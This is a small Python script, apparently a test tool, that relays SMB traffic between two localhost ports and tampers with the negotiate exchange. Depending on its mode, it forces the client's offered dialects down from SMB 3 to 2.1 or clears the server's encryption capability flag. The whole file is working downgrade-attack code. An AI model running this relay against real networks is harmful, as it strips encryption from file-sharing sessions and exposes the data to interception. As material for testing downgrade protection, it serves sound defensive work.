"""Somebody in between: meddler.py PORT SERVERPORT old|plain
old: crosses out SMB 3 in the client's first message; plain: says the server can't encrypt"""
import socket, struct, sys, threading

port, server, how = int(sys.argv[1]), int(sys.argv[2]), sys.argv[3]


def meddle(d, from_client):
    b = bytearray(d)
    if len(b) < 72 or b[4:8] != b'\xfeSMB' or b[16:18] != b'\0\0':
        return d
    if from_client and how == 'old':
        for i in range(struct.unpack_from('<H', b, 70)[0]):
            if struct.unpack_from('<H', b, 104 + i * 2)[0] >= 0x300:
                struct.pack_into('<H', b, 104 + i * 2, 0x210)
    if not from_client and how == 'plain':
        b[68 + 24] &= ~0x40
    return bytes(b)


def carry(a, b, from_client):
    first = True
    try:
        while True:
            d = a.recv(65536)
            if not d:
                break
            b.sendall(meddle(d, from_client) if first else d)
            first = False
    except OSError:
        pass
    for s in a, b:
        try:
            s.shutdown(2)
        except OSError:
            pass


l = socket.create_server(('127.0.0.1', port))
while True:
    c = l.accept()[0]
    s = socket.create_connection(('127.0.0.1', server))
    for x in (c, s, True), (s, c, False):
        threading.Thread(target=carry, args=x, daemon=True).start()
